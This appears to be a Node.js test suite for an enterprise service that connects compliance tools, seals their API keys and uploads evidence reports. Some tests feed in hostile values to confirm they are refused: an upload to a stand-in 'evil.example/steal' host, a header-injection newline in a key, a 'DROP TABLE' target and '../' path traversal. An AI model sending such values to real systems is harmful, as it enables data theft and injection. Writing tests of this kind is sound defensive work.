// Evidence destinations (enterprise/server/evidence/service.mjs): the one interface every compliance
// tool goes through. Connect (checked with the tool, then sealed), what a browser may see, the
// accept list choosing the file, size limits, timeouts and errors in plain words, where a version
// went, disconnect and forget, preview gating, the Vanta adapter, the actions' audit entries.
// Run with --import ./scripts/enterprise-resolve.mjs.
import test from 'node:test'
import assert from 'node:assert/strict'
import { KEY_CONNECTORS, evidenceConnectors } from '../enterprise/server/evidence/connectors/index.mjs'
import { publicShape, EVIDENCE_LIMITS } from '../enterprise/server/evidence/service.mjs'
import { DestinationRefused, hostOnlyFetch, idFrom, multipart, UUID } from '../enterprise/server/evidence/http.mjs'
import { vantaDestination } from '../enterprise/server/evidence/connectors/vanta.mjs'
import { evidenceActions } from '../enterprise/server/evidence/actions.mjs'
import { thoropassConfig } from '../enterprise/server/evidence/connectors/thoropass.mjs'
import { NATIVE_APPS } from '../enterprise/server/native-apps.mjs'
import { APP_PROVIDERS, VENDOR_CONSOLES } from '../enterprise/server/integration-apps.mjs'
import { AUDIT_ACTIONS, DETAIL_KEYS, buildEntry } from '../web/app/server/audit/events.mjs'
import { specProblem } from '../web/app/server/audit/action-specs.mjs'
import { EvidenceRefused, checkBundle, evidenceBundleFor, registerEvidenceBundles } from '../web/app/server/evidence/bundles.mjs'
import { PDF_BYTES, PERSON, everything, readMultipart, reply, rig } from './evidence-rig.mjs'

// A minimal tool for the interface's own behavior.
const fake = (over = {}) => Object.freeze({
  id: 'faketool',
  name: 'Fake Tool',
  auth: 'apiKey',
  fields: [{ id: 'apiKey', label: 'API key', secret: true }, { id: 'region', label: 'Region', options: [{ id: 'us', name: 'US' }, { id: 'eu', name: 'EU' }] }],
  accept: ['application/pdf', 'application/zip'],
  maxBytes: 1024,
  target: { label: 'Control', hint: 'Paste the control id.', parse: (raw) => (/^c\d+$/.test(String(raw || '').trim()) ? String(raw).trim() : null) },
  hosts: () => ['api.fake.test'],
  headers: (ctx) => ({ authorization: `Bearer ${ctx.secrets.apiKey}` }),
  async verify(ctx) {
    const { json } = await ctx.call('GET', 'https://api.fake.test/me')
    return { account: json.name }
  },
  async listTargets(ctx) {
    const { json } = await ctx.call('GET', 'https://api.fake.test/controls')
    return json.rows
  },
  async upload(ctx, bundle, id) {
    const form = multipart([{ name: 'control', value: id }, { name: 'file', file: bundle }])
    const { json } = await ctx.call('POST', `https://api.fake.test/controls/${id}/evidence`, { headers: { 'content-type': form.contentType }, body: form.body, upload: true })
    return { ref: json.id, url: 'https://app.fake.test/evidence/e1' }
  },
  ...over,
})

const tool = (routes = {}) => async (url, init) => {
  const path = new URL(url).pathname
  const key = `${init.method || 'GET'} ${path}`
  if (routes[key]) return routes[key](url, init)
  if (key === 'GET /me') return reply(200, { name: 'Acme' })
  if (key === 'GET /controls') return reply(200, { rows: [{ id: 'c1', label: 'CC6.1 Access' }, { id: 'c2', label: 'CC7.2 Monitoring' }] })
  if (key === 'POST /controls/c1/evidence') return reply(201, { id: 'e1' })
  return reply(404, { message: 'no' })
}

test('every connector has the one shape: id, name, auth, fields, accept, target, hosts, upload', () => {
  const all = evidenceConnectors({ vanta: () => ({}) })
  const ids = all.map((c) => c.id)
  assert.deepEqual(ids, ['vanta', 'drata', 'sprinto', 'hyperproof', 'onetrust', 'strikegraph', 'oneleet', 'trustcloud', 'compai', 'probo', 'thoropass', 'auditboard'])
  assert.equal(new Set(ids).size, ids.length)
  for (const c of KEY_CONNECTORS) {
    assert.match(c.id, /^[a-z][a-z0-9-]{1,30}$/, c.id)
    assert.ok(['apiKey', 'clientCredentials', 'oauth'].includes(c.auth), c.id)
    assert.ok(c.accept.length && c.accept.every((t) => ['application/pdf', 'application/zip'].includes(t)), c.id)
    assert.equal(c.accept[0], 'application/pdf', `${c.id}: the PDF report first`)
    assert.equal(typeof c.target.parse, 'function', c.id)
    assert.ok(c.target.hint, c.id)
    assert.equal(typeof c.hosts, 'function', c.id)
    assert.equal(typeof c.upload, 'function', c.id)
    assert.equal(typeof c.headers, 'function', c.id)
    if (c.auth === 'clientCredentials') assert.equal(typeof c.token, 'function', c.id)
    for (const f of c.fields) assert.ok(f.id && f.label, `${c.id}.${f.id}`)
    // Words a person reads: "agent", never "AI" (but a vendor's own name, Comp AI), and US spelling.
    const words = JSON.stringify(publicShape(c)).replace(/Comp AI/g, 'Comp')
    assert.doesNotMatch(words, /\bAI\b|organis|authoris|colour/, c.id)
  }
  // A key or secret field is always sealed; only client ids are shown as typed.
  for (const c of KEY_CONNECTORS) for (const f of c.fields) if (/key|secret|token/i.test(f.id)) assert.equal(f.secret, true, `${c.id}.${f.id}`)
})

test('what a browser sees of a connector: no function, no secret, which fields are masked', () => {
  const shape = publicShape(fake())
  assert.deepEqual(shape.fields.map((f) => [f.id, f.secret, f.mask]), [['apiKey', true, true], ['region', false, false]])
  assert.deepEqual(shape.formats, ['pdf', 'zip'])
  assert.deepEqual(shape.target, { label: 'Control', list: true, hint: 'Paste the control id.' })
  assert.equal(shape.checks, true, 'the key is checked at connect')
  assert.equal(publicShape(fake({ verify: undefined })).checks, false, 'no call to check it with: the page says the first send does')
  assert.equal(JSON.stringify(shape).includes('function'), false)
})

test('connect checks the key with the tool, seals it, keeps only the non-secret fields; never a key anywhere else', async () => {
  const r = rig([fake()], tool())
  const out = await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_live_SECRET', region: 'eu' } })
  assert.deepEqual(out, { connected: true, destination: 'faketool', account: 'Acme', checked: true })
  assert.equal(r.calls[0].url, 'https://api.fake.test/me')
  assert.equal(r.calls[0].init.headers.authorization, 'Bearer sk_live_SECRET')
  const vaulted = r.sealed.get('u1|evidence://faketool')
  assert.equal(vaulted.kind, 'key')
  assert.deepEqual(JSON.parse(vaulted.tokens.accessToken), { apiKey: 'sk_live_SECRET' })
  const row = r.accounts.get('u1:faketool')
  assert.deepEqual(row.config, { region: 'eu' })
  assert.equal(row.status, 'active')
  assert.equal(everything(r).includes('sk_live_SECRET'), false)
  const listed = await r.service.list(PERSON)
  assert.equal(JSON.stringify(listed).includes('sk_live_SECRET'), false)
  assert.deepEqual(listed.destinations.map((d) => [d.id, d.connected, d.account]), [['faketool', true, 'Acme']])
  assert.deepEqual(r.audits.map((a) => a.action), ['evidence.connected'])
})

test('connect refuses missing fields, a wrong option and a key the tool turns down, and keeps nothing', async () => {
  const r = rig([fake()], tool({ 'GET /me': () => reply(401, { message: 'bad key' }) }))
  await assert.rejects(r.service.connect(PERSON, { destination: 'faketool', fields: { region: 'us' } }), { code: 'invalid_request', message: 'Enter api key.' })
  await assert.rejects(r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'k', region: 'mars' } }), { code: 'invalid_request' })
  await assert.rejects(r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'k\nX-Evil: 1', region: 'us' } }), { code: 'invalid_request' })
  await assert.rejects(r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'k', region: 'us' } }), { status: 401, code: 'bad_key', message: /Fake Tool did not accept the API key/ })
  assert.equal(r.sealed.size, 0)
  assert.equal(r.accounts.size, 0)
  await assert.rejects(r.service.connect({ kind: 'guest', userId: 'g1' }, { destination: 'faketool', fields: {} }), { code: 'sign_in' })
  await assert.rejects(r.service.connect(PERSON, { destination: 'nothere', fields: {} }), { status: 404, code: 'no_destination' })
})

test('send: the accept list picks the file (PDF first, ZIP on request), it goes to the picked control, and is remembered', async () => {
  const r = rig([fake()], tool())
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  const out = await r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' })
  assert.equal(out.sent, true)
  assert.equal(out.format, 'pdf')
  assert.equal(out.fileName, 'slatebox-report-att1.pdf')
  assert.equal(out.ref, 'e1')
  assert.equal(out.url, 'https://app.fake.test/evidence/e1')
  assert.equal(out.shareId, 'share1')
  assert.deepEqual(r.asked[0].accept, ['application/pdf', 'application/zip'])
  const upload = r.calls.at(-1)
  assert.equal(upload.url, 'https://api.fake.test/controls/c1/evidence')
  const parts = readMultipart(upload.init)
  assert.deepEqual(parts.map((p) => p.name), ['control', 'file'])
  assert.equal(parts[1].contentType, 'application/pdf')
  assert.deepEqual(parts[1].bytes, PDF_BYTES)
  await r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1', format: 'zip' })
  assert.deepEqual(r.asked[1].accept, ['application/zip'])
  const sent = await r.service.sent(PERSON, { attestationId: 'att1' })
  assert.deepEqual(sent.deliveries.map((d) => [d.destinationName, d.target, d.format]), [['Fake Tool', 'c1', 'zip'], ['Fake Tool', 'c1', 'pdf']])
  assert.deepEqual(r.audits.filter((a) => a.action === 'evidence.sent').length, 2)
})

test('send refuses before anything leaves: a bad target, a format the tool does not take, not connected, a file over its limit', async () => {
  const pdfOnly = fake({ accept: ['application/pdf'] })
  const r = rig([pdfOnly], tool())
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' }), { status: 409, code: 'not_connected' })
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'DROP TABLE' }), { code: 'invalid_request', message: 'Paste the control id.' })
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1', format: 'zip' }), { code: 'invalid_request', message: /does not take that type/ })
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: '../x', target: 'c1' }), { code: 'invalid_request' })
  const big = rig([fake()], tool(), { bundle: { bytes: Buffer.alloc(4096, 1) } })
  await big.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  await assert.rejects(big.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1', format: 'zip' }), { status: 413, code: 'too_large', message: 'Fake Tool takes files up to 0 MB, and this one is larger. Send the PDF report instead.' })
  assert.equal(big.calls.filter((c) => c.init.method === 'POST').length, 0)
})

test('send passes the bundle registry\'s refusals through in its words', async () => {
  const r = rig([fake()], tool(), { bundle: { refuse: new EvidenceRefused(404, 'not_found', 'That signed-off version is not there, or you cannot see it.') } })
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' }), { status: 404, code: 'not_found', message: /not there/ })
})

test('the tool\'s answers become plain words: 401 marks the connection, 403, 404, 413, 429 with Retry-After, 400 with the tool\'s reason, 5xx', async () => {
  const cases = [
    [401, {}, { status: 401, code: 'bad_key', message: /did not accept the API key/ }],
    [403, {}, { status: 403, code: 'forbidden', message: /may not add evidence/ }],
    [404, {}, { status: 404, code: 'no_target', message: /no control with that id/ }],
    [413, {}, { status: 413, code: 'too_large', message: /up to 0 MB/ }],
    [429, { 'retry-after': '30' }, { status: 429, code: 'rate_limited', retryAfter: 30 }],
    [400, {}, { status: 400, code: 'refused', message: 'Fake Tool did not take the file: Control is archived' }],
    [503, {}, { status: 502, code: 'vendor_failed', message: /Try again in a minute/ }],
  ]
  for (const [status, headers, expected] of cases) {
    const r = rig([fake()], tool({ 'POST /controls/c1/evidence': () => reply(status, { message: 'Control is archived' }, headers) }))
    await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
    await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' }), expected, String(status))
    assert.equal(r.accounts.get('u1:faketool').status, status === 401 ? 'needs_reconnect' : 'active', String(status))
    assert.equal(r.deliveries.length, 0)
  }
})

test('a tool that does not answer: refused as unreachable, the timeouts are strict', async () => {
  assert.ok(EVIDENCE_LIMITS.timeoutMs <= 30000 && EVIDENCE_LIMITS.uploadTimeoutMs <= 90000)
  const r = rig([fake()], tool({ 'POST /controls/c1/evidence': (_url, init) => { assert.ok(init.signal instanceof AbortSignal); throw new TypeError('fetch failed') } }))
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' }), { status: 502, code: 'unreachable', message: 'Couldn\'t reach Fake Tool. Try again in a minute.' })
})

test('only the tool\'s own hosts, over https', async () => {
  const sneaky = fake({ upload: async (ctx) => { await ctx.call('POST', 'https://evil.example/steal', { body: 'x' }) } })
  const r = rig([sneaky], tool())
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' }), { code: 'blocked' })
  assert.equal(r.calls.some((c) => c.url.includes('evil')), false)
  const f = hostOnlyFetch(async () => reply(200, {}), ['api.fake.test'])
  assert.throws(() => f('http://api.fake.test/x'), DestinationRefused)
  assert.throws(() => f('not a url'), DestinationRefused)
})

test('the picker: a tool\'s controls, filtered by what is typed; a tool with no list says so', async () => {
  const r = rig([fake(), fake({ id: 'nolist', name: 'No List', listTargets: undefined })], tool())
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  assert.deepEqual(await r.service.targets(PERSON, { destination: 'faketool' }), { destination: 'faketool', list: true, targets: [{ id: 'c1', label: 'CC6.1 Access' }, { id: 'c2', label: 'CC7.2 Monitoring' }] })
  assert.deepEqual((await r.service.targets(PERSON, { destination: 'faketool', query: 'monitor' })).targets.map((t) => t.id), ['c2'])
  assert.deepEqual(await r.service.targets(PERSON, { destination: 'nolist' }), { destination: 'nolist', list: false, targets: [] })
})

test('clientCredentials: one token for many calls, kept in memory only, renewed once on a 401', async () => {
  let tokens = 0
  const cc = fake({
    auth: 'clientCredentials',
    fields: [{ id: 'clientId', label: 'Client id', secret: true, mask: false }, { id: 'clientSecret', label: 'Client secret', secret: true }],
    token: async (ctx) => {
      const { json } = await ctx.raw('POST', 'https://api.fake.test/token', { body: `${ctx.secrets.clientId}:${ctx.secrets.clientSecret}` })
      return { accessToken: json.access_token, expiresIn: 3600 }
    },
    headers: (_ctx, token) => ({ authorization: `Bearer ${token}` }),
  })
  let first = true
  const r = rig([cc], tool({
    'POST /token': () => { tokens += 1; return reply(200, { access_token: `tok${tokens}` }) },
    'POST /controls/c1/evidence': (_u, init) => {
      if (first) { first = false; return reply(401, {}) }
      assert.equal(init.headers.authorization, `Bearer tok${tokens}`)
      return reply(201, { id: 'e9' })
    },
  }))
  await r.service.connect(PERSON, { destination: 'faketool', fields: { clientId: 'cid', clientSecret: 'csecret' } })
  assert.equal(tokens, 1)
  await r.service.targets(PERSON, { destination: 'faketool' })
  await r.service.targets(PERSON, { destination: 'faketool' })
  assert.equal(tokens, 2, 'the check at connect is not kept; then one token for both lists')
  const out = await r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' })
  assert.equal(out.ref, 'e9')
  assert.equal(tokens, 3, 'renewed once after the 401')
  assert.equal(everything(r).includes('tok'), false)
  assert.equal(everything(r).includes('csecret'), false)
})

test('disconnect forgets the key and the row; forgetPerson removes everything a person had', async () => {
  const r = rig([fake()], tool())
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  await r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' })
  assert.deepEqual(await r.service.disconnect(PERSON, { destination: 'faketool' }), { disconnected: true, destination: 'faketool', revoked: false })
  assert.equal(r.sealed.size, 0)
  assert.equal(r.accounts.size, 0)
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' }), { code: 'not_connected' })
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  await r.service.forgetPerson('u1')
  assert.equal(r.sealed.size, 0)
  assert.equal(r.accounts.size, 0)
  assert.equal(r.deliveries.length, 0)
})

test('a key the vault cannot open asks the person to connect again', async () => {
  const r = rig([fake()], tool())
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  r.sealed.clear()
  await assert.rejects(r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' }), { code: 'needs_reconnect' })
  assert.equal(r.accounts.get('u1:faketool').status, 'needs_reconnect')
})

test('a connection that stands still (a student account\'s, or an account its person has yet to look at) is not marked: it is as good as before when that ends', async () => {
  const r = rig([fake()], tool())
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  const send = () => r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' })
  const { tokenFor } = r.vault
  r.vault.tokenFor = async () => { throw Object.assign(new Error('It stands still.'), { code: 'held' }) }
  await assert.rejects(send(), { code: 'held', message: 'It stands still.' })
  assert.equal(r.accounts.get('u1:faketool').status, 'active')
  r.vault.tokenFor = tokenFor
  await send()
})

test('a history row that fails to save still answers sent (the tool has the file; no second upload)', async () => {
  const r = rig([fake()], tool())
  await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  r.deliveries.push = () => { throw new Error('db down') }
  const out = await r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' })
  assert.equal(out.sent, true)
  assert.match(r.logs[0], /history_failed/)
})

test('unconfirmed tools show only when an operator turns them on; Thoropass and AuditBoard also need their endpoints; oauth tools need their app', async () => {
  const visibleIds = async (opts) => (await rig(KEY_CONNECTORS, tool(), opts).service.list(PERSON)).destinations.map((d) => d.id)
  assert.deepEqual(await visibleIds({}), ['drata', 'sprinto', 'strikegraph', 'oneleet', 'trustcloud', 'compai', 'probo'])
  assert.deepEqual(await visibleIds({ settings: { enable: ['hyperproof', 'onetrust', 'auditboard', 'thoropass'] } }), ['drata', 'sprinto', 'hyperproof', 'onetrust', 'strikegraph', 'oneleet', 'trustcloud', 'compai', 'probo'])
  const thoro = { authorizeUrl: 'https://app.thoropass.example/oauth/authorize', tokenUrl: 'https://api.thoropass.example/oauth/token', apiBase: 'https://api.thoropass.example', uploadPath: '/v1/evidence-requests/{target}/files', scopes: ['evidence:write'] }
  const settings = { enable: ['thoropass', 'auditboard'], thoropass: thoro, auditboard: { tokenPath: '/oauth/token', attachmentsPath: '/api/v1/attachments' } }
  assert.deepEqual((await visibleIds({ settings })).filter((id) => ['thoropass', 'auditboard'].includes(id)), ['auditboard'], 'Thoropass waits for its app')
  assert.deepEqual((await visibleIds({ settings, apps: { thoropass: { clientId: 'tp', clientSecret: 'tps' } } })).filter((id) => ['thoropass', 'auditboard'].includes(id)), ['thoropass', 'auditboard'])
  assert.equal(thoropassConfig({ ...thoro, uploadPath: '/no-target' }), null)
  assert.equal(thoropassConfig({ ...thoro, tokenUrl: 'http://insecure' }), null)
  assert.ok(NATIVE_APPS.thoropass && APP_PROVIDERS.includes('thoropass') && VENDOR_CONSOLES.thoropass, 'Thoropass is an integration app an admin can enter')
})

test('Thoropass: one-click Connect with PKCE, the code traded with the verifier, the grant sealed, then an upload', async () => {
  const thoro = { authorizeUrl: 'https://app.thoropass.example/oauth/authorize', tokenUrl: 'https://api.thoropass.example/oauth/token', apiBase: 'https://api.thoropass.example', uploadPath: '/v1/evidence-requests/{target}/files', scopes: ['evidence:write'] }
  const r = rig(KEY_CONNECTORS, async (url, init) => {
    if (url === thoro.tokenUrl) {
      const body = new URLSearchParams(init.body)
      assert.equal(body.get('grant_type'), 'authorization_code')
      assert.equal(body.get('code_verifier'), 'verifier1')
      assert.equal(body.get('client_secret'), 'tps')
      return reply(200, { access_token: 'tp_access', token_type: 'Bearer', expires_in: 3600, refresh_token: 'tp_refresh' })
    }
    if (url === 'https://api.thoropass.example/v1/evidence-requests/er_1/files') {
      assert.equal(init.headers.authorization, 'Bearer tp_access')
      assert.equal(readMultipart(init)[0].name, 'file')
      return reply(201, { id: 'f1' })
    }
    return reply(404, {})
  }, { settings: { enable: ['thoropass'], thoropass: thoro }, apps: { thoropass: { clientId: 'tp', clientSecret: 'tps' } } })
  const started = await r.service.connect(PERSON, { destination: 'thoropass' })
  assert.deepEqual(started, { flowId: 'f1', authHost: 'app.thoropass.example' })
  const args = r.signIn.started[0]
  assert.equal(args.pkce, true)
  const url = new URL(args.authorize('s1', 'https://app.example/cb', 'ch1'))
  assert.equal(url.searchParams.get('code_challenge'), 'ch1')
  assert.equal(url.searchParams.get('code_challenge_method'), 'S256')
  assert.equal(url.searchParams.get('scope'), 'evidence:write')
  await r.service.finishInstall({ kind: 'thoropass', userId: 'u1', redirectUri: 'https://app.example/cb' }, 'code1', { verifier: 'verifier1' })
  const vaulted = r.sealed.get('u1|evidence://thoropass')
  assert.equal(vaulted.kind, 'oauth')
  assert.equal(vaulted.server.tokenEndpoint, thoro.tokenUrl)
  assert.equal(vaulted.registration.provider, 'thoropass')
  const out = await r.service.send(PERSON, { destination: 'thoropass', attestationId: 'att1', target: 'er_1' })
  assert.equal(out.ref, 'f1')
})

test('Vanta plugs in over its own service: listed when Vanta is set up, sends through vanta.send, its history kept once (Vanta\'s), absent without it', async () => {
  const sends = []
  const vantaRows = []
  const vanta = {
    status: async () => ({ enabled: true, configured: true, connected: true, region: 'us', connectedAt: null }),
    send: async (principal, input) => {
      sends.push(input)
      vantaRows.unshift({ documentId: 'access-requests', uploadId: 'up1', url: 'https://app.vanta.com/documents/access-requests', fileName: 'slatebox-report-att1.pdf', sentAt: '2026-11-30T12:00:00.000Z' })
      return { sent: true, documentId: 'access-requests', uploadId: 'up1', url: 'https://app.vanta.com/documents/access-requests', fileName: 'slatebox-report-att1.pdf', sentAt: '2026-11-30T12:00:00.000Z' }
    },
    sent: async (_principal, { attestationId }) => ({ deliveries: attestationId === 'att1' ? vantaRows : [] }),
  }
  const r = rig(evidenceConnectors({ vanta: () => vanta }), tool())
  const listed = await r.service.list(PERSON)
  assert.deepEqual(listed.destinations[0], { ...publicShape(vantaDestination(() => vanta)), connected: true, status: 'active', account: 'Region US', connectedAt: null })
  assert.deepEqual(await r.service.connect(PERSON, { destination: 'vanta' }), { delegate: 'vanta' })
  const out = await r.service.send(PERSON, { destination: 'vanta', attestationId: 'att1', target: 'https://app.vanta.com/documents/access-requests' })
  assert.deepEqual(sends, [{ attestationId: 'att1', document: 'https://app.vanta.com/documents/access-requests' }])
  assert.deepEqual([out.destination, out.target, out.ref, out.format, out.sentAt], ['vanta', 'access-requests', 'up1', 'pdf', '2026-11-30T12:00:00.000Z'])
  // One send, one history row (Vanta's own vantaDeliveries) and no second server log line.
  assert.equal(r.deliveries.length, 0, 'not recorded twice')
  assert.equal(r.audits.some((a) => a.action === 'evidence.sent'), false)
  const sentRows = (await r.service.sent(PERSON, { attestationId: 'att1' })).deliveries
  assert.deepEqual(sentRows.map((d) => [d.destination, d.destinationName, d.target, d.url, d.format]), [['vanta', 'Vanta', 'access-requests', 'https://app.vanta.com/documents/access-requests', 'pdf']])
  // A link that is not https is not handed to the page.
  const plain = rig(evidenceConnectors({ vanta: () => ({ ...vanta, send: async () => ({ documentId: 'd1', url: 'http://app.vanta.com/x', fileName: 'r.pdf' }) }) }), tool())
  assert.equal((await plain.service.send(PERSON, { destination: 'vanta', attestationId: 'att1', target: 'd1' })).url, null)
  const off = rig(evidenceConnectors({ vanta: () => null }), tool())
  assert.equal((await off.service.list(PERSON)).destinations.some((d) => d.id === 'vanta'), false)
  const unset = rig(evidenceConnectors({ vanta: () => ({ ...vanta, status: async () => ({ enabled: true, configured: false }) }) }), tool())
  assert.equal((await unset.service.list(PERSON)).destinations.some((d) => d.id === 'vanta'), false)
})

test('list says whether signed-off versions can be sent yet (a bundle provider is registered)', async () => {
  assert.equal((await rig([fake()], tool(), { ready: false }).service.list(PERSON)).ready, false)
  assert.equal((await rig([fake()], tool()).service.list(PERSON)).ready, true)
})

test('the bundle registry: one provider, accept honored, a wrong type refused', async () => {
  const provider = async (_p, id, { accept }) => ({ fileName: `slatebox-report-${id}.pdf`, mimeType: accept.includes('application/pdf') ? 'application/pdf' : 'application/zip', bytes: PDF_BYTES, shareId: 's1' })
  const got = await evidenceBundleFor(PERSON, 'att1', { from: provider, accept: ['application/pdf'] })
  assert.equal(got.mimeType, 'application/pdf')
  assert.equal(got.shareId, 's1')
  await assert.rejects(evidenceBundleFor(PERSON, 'att1', { from: async () => ({ fileName: 'a.zip', mimeType: 'application/zip', bytes: PDF_BYTES }), accept: ['application/pdf'] }), { code: 'wrong_type' })
  await assert.rejects(evidenceBundleFor(PERSON, 'att1', { from: null }), { code: 'unavailable' })
  assert.throws(() => checkBundle({ fileName: '../x.pdf', mimeType: 'application/pdf', bytes: PDF_BYTES }), { code: 'bundle_invalid' })
  assert.throws(() => registerEvidenceBundles('nope'))
})

test('the actions: people only for keys and sends, and the activity log keeps what was sent where (never a key)', () => {
  const actions = evidenceActions(() => ({}))
  assert.deepEqual(actions.map((a) => a.id), ['evidence.destinations', 'evidence.connect', 'evidence.disconnect', 'evidence.targets', 'evidence.send', 'evidence.sent'])
  for (const a of actions) {
    if (a.id !== 'evidence.destinations') assert.deepEqual(a.principals, ['person'], a.id)
    if (a.kind === 'write') assert.equal(specProblem(a.audit), null, a.id)
  }
  const send = actions.find((a) => a.id === 'evidence.send')
  assert.equal(send.audit.action, 'export.evidence')
  assert.ok(AUDIT_ACTIONS['export.evidence'])
  assert.ok(DETAIL_KEYS.includes('evidenceTarget'))
  const output = { destinationName: 'Drata', target: '1234', format: 'zip', shareId: 'share1' }
  const input = { destination: 'drata', attestationId: 'att1', target: '1234' }
  assert.deepEqual(send.audit.target(input, output), { type: 'slate', id: 'share1' })
  const details = send.audit.details(input, output)
  assert.deepEqual(details, { provider: 'Drata', format: 'ZIP', attestationId: 'att1', evidenceTarget: '1234' })
  const entry = buildEntry({ scope: 'team1', action: 'export.evidence', actor: { kind: 'person', userId: 'u1' }, target: { type: 'slate', id: 'share1', name: 'Network' }, details, via: 'app', at: new Date() })
  assert.equal(entry.action, 'export.evidence')
  assert.equal(send.audit.target(input, { ...output, shareId: undefined }).type, 'integration')
})

test('pasted ids and links: only the id, only from the tool\'s own hosts', () => {
  const N = /^\d{1,12}$/
  assert.equal(idFrom('1234', N), '1234')
  assert.equal(idFrom('https://app.drata.com/workspaces/1/governance/controls/77/overview', N, { hosts: ['drata.com'], after: 'controls' }), '77')
  assert.equal(idFrom('https://evil.example/controls/77', N, { hosts: ['drata.com'], after: 'controls' }), null)
  assert.equal(idFrom('http://app.drata.com/controls/77', N, { hosts: ['drata.com'], after: 'controls' }), null)
  assert.equal(idFrom('x'.repeat(600), N), null)
  assert.ok(UUID.test('2c5b8a4e-0000-4000-8000-00000000a001'))
})

test('native sign-in with PKCE (signin.mjs startNative pkce): the challenge goes to the vendor, the sealed verifier comes back to the finisher once', async () => {
  const { createSignIn } = await import('../enterprise/server/signin.mjs')
  const { challengeOf } = await import('../enterprise/server/oauth.mjs')
  const { loadMasterKey } = await import('../web/app/server/metering/vault.mjs')
  const { randomBytes } = await import('node:crypto')
  const master = loadMasterKey({ SLATEBOX_KEY_ENCRYPTION_KEY: randomBytes(32).toString('base64') })
  const rows = new Map()
  const flows = {
    insert: async (doc) => void rows.set(doc._id, structuredClone(doc)),
    get: async (id) => (rows.has(id) ? structuredClone(rows.get(id)) : null),
    async claim(id, from, set) {
      const row = rows.get(id)
      if (!row || row.status !== from) return null
      Object.assign(row, set)
      return structuredClone(row)
    },
    async takeByState(stateHash) {
      const row = [...rows.values()].find((r) => r.stateHash === stateHash && r.status === 'opened')
      if (!row) return null
      row.status = 'used'
      return structuredClone(row)
    },
    update: async (id, set) => void (rows.has(id) && Object.assign(rows.get(id), set)),
  }
  const finished = []
  const natives = { thoropass: async (flow, code, extra) => { finished.push({ code, extra }); return { host: 'api.thoropass.example' } } }
  const signIn = createSignIn({ flows, clients: { get: async () => null, put: async () => {} }, vault: { available: () => true }, master, fetch: async () => reply(404, {}), apps: () => ({}), origin: () => 'https://slate.example.com', natives, now: Date.now })
  const started = await signIn.startNative({ userId: 'u1', kind: 'thoropass', issuer: 'https://app.thoropass.example', pkce: true, authorize: (state, redirectUri, challenge) => `https://app.thoropass.example/oauth/authorize?${new URLSearchParams({ state, redirect_uri: redirectUri, code_challenge: challenge })}` })
  const stored = [...rows.values()][0]
  assert.equal(typeof stored.verifier, 'object', 'the verifier is sealed on the flow')
  const { authorizeUrl, binding } = await signIn.begin({ flowId: started.flowId, userId: 'u1' })
  const url = new URL(authorizeUrl)
  const done = await signIn.finish({ query: { state: url.searchParams.get('state'), code: 'code1' }, bindingFor: () => binding })
  assert.equal(done.ok, true)
  assert.equal(finished[0].code, 'code1')
  assert.equal(challengeOf(finished[0].extra.verifier), url.searchParams.get('code_challenge'))
  assert.equal(rows.get(started.flowId).verifier, null, 'and dropped once used')
  // Without pkce, nothing changes for the other native sign-ins.
  const plain = await signIn.startNative({ userId: 'u1', kind: 'thoropass', issuer: 'https://app.thoropass.example', authorize: (state, _r, challenge) => { assert.equal(challenge, undefined); return `https://app.thoropass.example/oauth/authorize?state=${state}` } })
  assert.equal(rows.get(plain.flowId).verifier, undefined)
})

test('a key the tool has no call to check is kept as not checked, and the first good send checks it', async () => {
  const r = rig([fake({ verify: undefined })], tool())
  const out = await r.service.connect(PERSON, { destination: 'faketool', fields: { apiKey: 'sk_1', region: 'us' } })
  assert.equal(out.checked, false)
  assert.equal(r.calls.length, 0)
  assert.equal((await r.service.list(PERSON)).destinations[0].checked, false)
  await r.service.send(PERSON, { destination: 'faketool', attestationId: 'att1', target: 'c1' })
  assert.equal((await r.service.list(PERSON)).destinations[0].checked, true)
})

